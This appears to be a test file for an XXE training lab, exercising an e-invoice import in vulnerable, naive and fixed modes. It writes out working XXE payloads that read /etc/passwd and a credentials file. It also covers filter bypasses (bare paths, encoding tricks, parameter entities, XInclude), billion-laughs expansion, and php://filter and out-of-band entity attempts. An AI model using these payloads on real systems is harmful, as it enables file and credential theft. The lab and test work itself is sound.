// A05 xxe-file-read: Finance → Supplier e-invoices, the intranet's e-invoice import. Finance pastes a supplier's XML
// invoice and gets a preview. Vulnerable parses with LIBXML_NOENT | LIBXML_DTDLOAD, so an external entity in the
// note shows a file of the server: /etc/passwd, then the payment run's SFTP credentials. Naive refuses `file://` in
// the text, but libxml takes a bare path too. Fixed parses without entity expansion or DTD loading and refuses any
// DOCTYPE; a plain invoice still previews.
import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, a05Base, closeTraceCursors, demoFence, demoFences, getPage, postForm, resetA05Intranet, traceCursor } from "./helpers.ts";
import type { PageResult } from "./helpers.ts";

const ID = "xxe-file-read";
const LESSON = "A05/xxe/invoice-import.md";
const MODES = ["vulnerable", "naive", "fixed"] as const;
type Mode = (typeof MODES)[number];
const base = (mode: Mode) => a05Base(ID, mode);

const SFTP_PASSWORD = "DEMO-BANKGIROT-SFTP-NOT-REAL"; // secret-scan:allow
const INVALID = "That is not a valid e-invoice.";
const NO_FILES = "Invoices may not point to files.";
const NO_DOCTYPE = "Invoices with a DOCTYPE are not accepted.";

const invoice = (doctype: string, note: string) =>
  `<?xml version="1.0"?>${doctype}<Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>${note}</Note></Invoice>`;
const withEntity = (system: string) => invoice(`<!DOCTYPE Invoice [<!ENTITY note SYSTEM "${system}">]>`, "&note;");

const P1 = withEntity("file:///etc/passwd");
const P2 = withEntity("file:///var/www/data/finance/bankgirot.ini");
const P3 = withEntity("/var/www/data/finance/bankgirot.ini");
const LEGIT = invoice("", "Winter boots, 30 pairs");

beforeEach(resetA05Intranet);
afterEach(closeTraceCursors);

const preview = (mode: Mode, xml: string): Promise<PageResult> => postForm(`${base(mode)}finance/import`, { xml });

/** The preview's note, as the page shows it (unescaped back), or null when the page has no preview. */
function note(r: PageResult): string | null {
  const m = /<pre class="output document invoice-note" aria-label="Note">([\s\S]*?)<\/pre>/.exec(r.text);
  if (!m) return null;
  return m[1]!.replaceAll("&lt;", "<").replaceAll("&gt;", ">").replaceAll("&quot;", '"').replaceAll("&#039;", "'").replaceAll("&amp;", "&");
}
function previews(r: PageResult, what: string): string {
  assert.equal(r.status, 200, `${what}: ${r.text.slice(0, 300)}`);
  assert.match(r.text, /<table class="invoice-preview">/, `${what}: the preview table`);
  assert.match(r.text, /<th scope="col">Supplier<\/th><th scope="col">Invoice number<\/th><th scope="col">Amount \(SEK\)<\/th>/, what);
  assert.match(r.text, /<td>Fjällgear AB<\/td><td>FG-2021-1188<\/td><td class="amount">12 450<\/td>/, what);
  assert.doesNotMatch(r.text, /<p class="alert" role="alert">/, `${what}: no refusal`);
  const n = note(r);
  assert.notEqual(n, null, `${what}: the note`);
  return n!;
}
function refused(r: PageResult, message: string, what: string): void {
  assert.equal(r.status, 400, `${what}: ${r.text.slice(0, 300)}`);
  assert.ok(r.text.includes(`<p class="alert" role="alert">${message}</p>`), `${what}: ${message}`);
  assert.doesNotMatch(r.text, /<table class="invoice-preview">/, `${what}: no preview`);
  assert.doesNotMatch(r.text, /root:x:0:0:|DEMO-BANKGIROT|nordvik-payments/, `${what}: no file content`);
}

test("the lesson's fences are the brief's: P1, P2; P2, P3; P3 and a plain invoice", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim"), [P1, P2, P2, P3, P3, LEGIT]);
  assert.deepEqual(await demoFences(LESSON, "victim-link"), []);
  assert.deepEqual(await demoFences(LESSON, "attacker-terminal"), []);
  assert.equal(await demoFence(LESSON, "victim", "file:///etc/passwd"), P1);
});

test("the import page: a textarea named xml (at most 16 KB), Preview import, quiet, with frame.js", async () => {
  for (const mode of MODES) {
    const r = await getPage(`${base(mode)}finance/import`);
    assert.equal(r.status, 200, mode);
    assert.match(r.text, /<h1>Supplier e-invoices<\/h1>/, mode);
    assert.match(r.text, new RegExp(`<form class="row-form import-form" method="post" action="/v/${ID}/${mode}/finance/import" autocomplete="off">`), mode);
    assert.match(r.text, /<textarea name="xml" rows="2" maxlength="16384" required autocomplete="off" autocapitalize="none" spellcheck="false" data-1p-ignore data-bwignore data-lpignore="true" data-form-type="other"><\/textarea>/, mode);
    assert.match(r.text, /<button type="submit">Preview import<\/button>/, mode);
    assert.match(r.text, /<a href="[^"]*finance\/import" aria-current="page">Supplier e-invoices<\/a>/, `${mode}: the sidebar`);
    assert.match(r.text, /<html lang="en" data-presenter-origin="http:\/\/127\.0\.0\.1:\d+">/, mode);
    assert.match(r.text, /<script src="\/static\/frame\.js" defer><\/script>/, mode);
    assert.doesNotMatch(r.text, /<script>|style="/, `${mode}: no inline script or style`);
    assert.equal((await getPage(`${base(mode)}finance/nothing`)).status, 404, `${mode}: other paths`);
  }
});

test("vulnerable: P1 shows root:x:0:0: in the note; P2 shows DEMO-BANKGIROT-SFTP-NOT-REAL", async () => {
  const passwd = previews(await preview("vulnerable", P1), "vulnerable P1");
  assert.match(passwd, /^root:x:0:0:root:\/root:\/bin\/bash$/m);
  assert.match(passwd, /^www-data:x:33:33:/m);
  const ini = previews(await preview("vulnerable", P2), "vulnerable P2");
  assert.equal(ini, `; Bankgirot file transfer: the weekly supplier payment run\nhost = sftp.bankgirot.example\nuser = nordvik-payments\npassword = ${SFTP_PASSWORD}\n`);
  // The bare path works on Vulnerable too (libxml takes it as a file name).
  assert.match(previews(await preview("vulnerable", P3), "vulnerable P3"), new RegExp(SFTP_PASSWORD));
  // The plain invoice previews as well.
  assert.equal(previews(await preview("vulnerable", LEGIT), "vulnerable legit"), "Winter boots, 30 pairs");
});

test("naive: P2 is refused with Invoices may not point to files.; P3 shows the password", async () => {
  refused(await preview("naive", P2), NO_FILES, "naive P2");
  refused(await preview("naive", P1), NO_FILES, "naive P1");
  refused(await preview("naive", withEntity("FILE:///etc/passwd")), NO_FILES, "naive upper case");
  assert.match(previews(await preview("naive", P3), "naive P3"), new RegExp(`^password = ${SFTP_PASSWORD}$`, "m"));
  assert.match(previews(await preview("naive", withEntity("/etc/passwd")), "naive bare passwd"), /^root:x:0:0:/m);
  assert.equal(previews(await preview("naive", LEGIT), "naive legit"), "Winter boots, 30 pairs");
});

test("fixed: P1, P2 and P3 are refused with the DOCTYPE message; the legit invoice previews Fjällgear AB and 12 450", async () => {
  for (const [name, xml] of [["P1", P1], ["P2", P2], ["P3", P3]] as const) refused(await preview("fixed", xml), NO_DOCTYPE, `fixed ${name}`);
  assert.equal(previews(await preview("fixed", LEGIT), "fixed legit"), "Winter boots, 30 pairs");
});

/** POSTs `xml` as the raw bytes given (percent-encoded), so a UTF-16 document arrives as UTF-16. */
async function previewBytes(mode: Mode, bytes: Buffer): Promise<PageResult> {
  const body = "xml=" + Array.from(bytes, (b) => `%${b.toString(16).padStart(2, "0")}`).join("");
  const res = await fetch(`${base(mode)}finance/import`, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded" }, body, signal: AbortSignal.timeout(10_000) });
  return { status: res.status, text: await res.text(), location: res.headers.get("location") ?? "", setCookies: res.headers.getSetCookie() };
}

test("fixed (Review Focus 3): parameter entities, PUBLIC ids, UTF-16, xi:include and a DOCTYPE after a comment show no file", async () => {
  const tricks: [string, string][] = [
    ["parameter entity", invoice('<!DOCTYPE Invoice [<!ENTITY % p SYSTEM "/etc/passwd"> %p;]>', "x")],
    ["external parameter DTD", invoice('<!DOCTYPE Invoice [<!ENTITY % d SYSTEM "file:///var/www/data/finance/bankgirot.ini"> %d;]>', "x")],
    ["PUBLIC id", invoice('<!DOCTYPE Invoice [<!ENTITY note PUBLIC "x" "/etc/passwd">]>', "&note;")],
    ["external subset", invoice('<!DOCTYPE Invoice SYSTEM "/var/www/data/finance/bankgirot.ini">', "x")],
    ["comment first", `<?xml version="1.0"?><!-- supplier export --><!DOCTYPE Invoice [<!ENTITY note SYSTEM "/etc/passwd">]><Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>&note;</Note></Invoice>`],
    ["xi:include", `<?xml version="1.0"?><Invoice xmlns:xi="http://www.w3.org/2001/XInclude"><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note><xi:include href="/etc/passwd" parse="text"/></Note></Invoice>`],
  ];
  const results: [string, PageResult][] = [];
  for (const [name, xml] of tricks) results.push([name, await preview("fixed", xml)]);
  const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(P3.replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="UTF-16"?>'), "utf16le")]);
  results.push(["UTF-16 with a BOM", await previewBytes("fixed", utf16)]);
  for (const [name, r] of results) {
    assert.doesNotMatch(r.text, /root:x:0:0:|DEMO-BANKGIROT|nordvik-payments|sftp\.bankgirot/, `fixed ${name}: no file content`);
    if (name === "xi:include") assert.equal(previews(r, name).trim(), "", `${name}: XInclude is not processed`);
    else assert.ok(r.text.includes(`<p class="alert" role="alert">${NO_DOCTYPE}</p>`) || r.text.includes(`<p class="alert" role="alert">${INVALID}</p>`), `fixed ${name}: refused (${r.status})`);
  }
  // UTF-16 really is read as UTF-16: Vulnerable expands it, so Fixed's refusal is not a decoding failure.
  assert.match(previews(await previewBytes("vulnerable", utf16), "vulnerable UTF-16"), new RegExp(SFTP_PASSWORD));
});

test("vulnerable: a billion-laughs document is refused within 2 s and /healthz.php still answers ok", async () => {
  const lol = (n: number) => `<!ENTITY lol${n} "${`&lol${n - 1};`.repeat(10)}">`;
  const doctype = `<!DOCTYPE Invoice [<!ENTITY lol0 "lol">${Array.from({ length: 9 }, (_, i) => lol(i + 1)).join("")}]>`;
  const started = Date.now();
  const r = await preview("vulnerable", invoice(doctype, "&lol9;"));
  assert.ok(Date.now() - started < 2000, `answered in ${Date.now() - started} ms`);
  refused(r, INVALID, "billion laughs");
  const health = await getPage(`${ORIGINS.intranet}/healthz.php`);
  assert.equal(health.status, 200);
  assert.equal(health.text, "ok");
});

test("the lab's bounds, on Vulnerable and Naive: no entity reaches the network or a php:// wrapper, /proc and files over 8 KiB stay closed", async () => {
  for (const mode of ["vulnerable", "naive"] as const) {
    for (const system of ["http://10.68.0.20:8000/oob/vulnerable/xxe", "php://filter/convert.base64-encode/resource=/etc/passwd", "/proc/self/environ", "/dev/zero", "/var/www/data/finance", "/etc/mime.types"]) {
      const started = Date.now();
      const r = await preview(mode, withEntity(system));
      assert.ok(Date.now() - started < 2000, `${mode} ${system}: ${Date.now() - started} ms`);
      assert.equal(previews(r, `${mode} ${system}`), "", `${mode} ${system}: nothing loaded`);
    }
    // A file just under the 8 KiB bound still loads (the note shows its first 4 KB).
    assert.match(previews(await preview(mode, withEntity("/usr/share/common-licenses/CC0-1.0")), `${mode} CC0-1.0`), /Creative Commons/);
  }
});

test("the lab's bounds: an external entity copied into many references cannot exhaust the intranet's memory", async () => {
  const big = "/usr/share/common-licenses/CC0-1.0"; // 7 KB of plain text: about the largest file the loader hands back
  const head = `<?xml version="1.0"?><!DOCTYPE Invoice [<!ENTITY a SYSTEM "${big}">]><Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>`;
  const tail = "</Note></Invoice>";
  const flat = head + "&a;".repeat(Math.floor((16_384 - Buffer.byteLength(head + tail)) / 3)) + tail;
  // Nested internal entities, each made of references to the one before: a fan-out the document's size allows.
  const nested = `<?xml version="1.0"?><!DOCTYPE Invoice [<!ENTITY a SYSTEM "${big}"><!ENTITY b "${"&a;".repeat(30)}"><!ENTITY c "${"&b;".repeat(30)}"><!ENTITY d "${"&c;".repeat(30)}">]><Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>&d;&d;&d;</Note></Invoice>`;
  for (const mode of ["vulnerable", "naive"] as const) {
    for (const [name, xml] of [["flat", flat], ["nested", nested]] as const) {
      assert.ok(Buffer.byteLength(xml) <= 16_384, `${name} fits the body cap`);
      const started = Date.now();
      const r = await preview(mode, xml);
      assert.ok(Date.now() - started < 3000, `${mode} ${name}: ${Date.now() - started} ms`);
      refused(r, INVALID, `${mode} ${name}`);
    }
  }
  const health = await getPage(`${ORIGINS.intranet}/healthz.php`);
  assert.equal(health.status, 200);
  assert.equal(health.text, "ok");
  // A real invoice may still use a few references (&amp; in a name).
  assert.equal(previews(await preview("vulnerable", invoice("", "Boots &amp; socks &amp; laces")), "a few references"), "Boots & socks & laces");
});

test("the lab's bounds: an encoding that spells & differently (UTF-7, EBCDIC) is not a valid e-invoice", async () => {
  // Both parse on an unbounded Vulnerable and show /etc/passwd: the bound refuses them before the parser sees them.
  const body = '<!DOCTYPE Invoice [<!ENTITY note SYSTEM "/etc/passwd">]><Invoice><Supplier>Fjallgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>+ACY-note;</Note></Invoice>';
  refused(await preview("vulnerable", `<?xml version="1.0" encoding="UTF-7"?>${body}`), INVALID, "UTF-7");
  // The same invoice in IBM037 (EBCDIC), with &note; as EBCDIC spells it.
  const ebcdic = Buffer.from("TG+nlJNApYWZoomWlX5/8Uvwf0CFlYOWhImVh35/ycLU8PP3f29uTFrE1sPj6NfFQMmVpZaJg4VAukxaxdXjyePoQJWWo4VA4uji48XUQH9hhaODYZeBoqKmhH9uu25MyZWllomDhW5M4qSXl5OJhZluxpGBk5OHhYGZQMHCTGHipJeXk4mFmW5M1aSUgoWZbsbHYPLw8vFg8fH4+Exh1aSUgoWZbkzBlJaklaNu8fL09fBMYcGUlqSVo25M1ZajhW5QlZajhV5MYdWWo4VuTGHJlaWWiYOFbg==", "base64");
  refused(await previewBytes("vulnerable", ebcdic), INVALID, "EBCDIC");
  refused(await preview("vulnerable", LEGIT.replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="ISO-8859-1"?>')), INVALID, "a declared 8-bit encoding");
  // UTF-8 and UTF-16 (the Review Focus test) are what e-invoices use.
  assert.equal(previews(await preview("fixed", LEGIT.replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="UTF-8"?>')), "declared UTF-8"), "Winter boots, 30 pairs");
});

test("the lab's bounds: a byte order mark or anything else before the declaration does not hide its encoding", async () => {
  // A UTF-8 BOM before a UTF-7 declaration: libxml reads the rest as UTF-7, so each `+ACY-a;` is a reference the
  // count of `&` would not see. 40 of them would copy /etc/passwd 40 times on an unbounded Vulnerable.
  const doc = (decl: string) => `${decl}<!DOCTYPE Invoice [<!ENTITY a SYSTEM "/etc/passwd">]><Invoice><Supplier>Fjallgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>${"+ACY-a;".repeat(40)}</Note></Invoice>`;
  const utf7 = '<?xml version="1.0" encoding="UTF-7"?>';
  const cases: [string, Buffer][] = [
    ["UTF-8 BOM, then UTF-7", Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(doc(utf7))])],
    ["UTF-8 BOM, then UTF-7 in single quotes", Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(doc("<?xml version='1.0' encoding='utf-7'?>"))])],
    ["UTF-16 BOM, then UTF-7", Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(doc(utf7), "utf16le")])],
    ["whitespace, then UTF-7", Buffer.from(` \n${doc(utf7)}`)],
  ];
  for (const mode of ["vulnerable", "naive", "fixed"] as const) {
    for (const [name, bytes] of cases) refused(await previewBytes(mode, bytes), INVALID, `${mode} ${name}`);
  }
  // A BOM before an ordinary invoice is fine: it is how some systems write UTF-8.
  const bom = Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(LEGIT.replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="UTF-8"?>'))]);
  assert.equal(previews(await previewBytes("fixed", bom), "fixed BOM legit"), "Winter boots, 30 pairs");
  assert.equal(previews(await previewBytes("vulnerable", Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(P1)])), "vulnerable BOM P1").split("\n")[0], "root:x:0:0:root:/root:/bin/bash");
});

test("bad input: empty, oversized, not XML and the wrong document are not valid e-invoices", async () => {
  refused(await preview("vulnerable", ""), INVALID, "empty");
  refused(await preview("vulnerable", "Winter boots"), INVALID, "not XML");
  refused(await preview("vulnerable", "<Order><Supplier>Fjällgear AB</Supplier></Order>"), INVALID, "not an Invoice");
  refused(await preview("vulnerable", LEGIT.replace("12450", "a lot")), INVALID, "a bad amount");
  refused(await preview("fixed", LEGIT + " ".repeat(16_385 - Buffer.byteLength(LEGIT))), "An e-invoice may be at most 16 KB.", "oversized");
  assert.equal(previews(await preview("fixed", LEGIT + " ".repeat(16_384 - Buffer.byteLength(LEGIT))), "16 KB exactly"), "Winter boots, 30 pairs");
  // The note is cut at 4 KB.
  assert.equal(Buffer.byteLength(previews(await preview("fixed", invoice("", "x".repeat(5000))), "long note")), 4096);
  // The posted XML is shown again, escaped.
  const again = await preview("fixed", LEGIT);
  assert.ok(again.text.includes("&lt;Supplier&gt;Fjällgear AB&lt;/Supplier&gt;"), "the textarea keeps the invoice");
  assert.ok(again.text.includes("&lt;/Invoice&gt;</textarea>"), "the textarea keeps the invoice, escaped");
});

test("the trace notes the expansion and both refusals", async () => {
  const v = await traceCursor(ID, "intranet", "vulnerable");
  await preview("vulnerable", P1);
  const expanded = await v.next((e) => e["mode"] === "vulnerable" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(expanded["detail"], "invoice import: DOCTYPE with external entity → expanded");

  const n = await traceCursor(ID, "intranet", "naive");
  await preview("naive", P2);
  const files = await n.next((e) => e["mode"] === "naive" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(files["detail"], "invoice import: refused (file://)");
  const later = await traceCursor(ID, "intranet", "naive");
  await preview("naive", P3);
  const bypass = await later.next((e) => e["mode"] === "naive" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(bypass["detail"], "invoice import: DOCTYPE with external entity → expanded");

  const f = await traceCursor(ID, "intranet", "fixed");
  await preview("fixed", P3);
  const doctype = await f.next((e) => e["mode"] === "fixed" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(doctype["detail"], "invoice import: refused (DOCTYPE)");
});
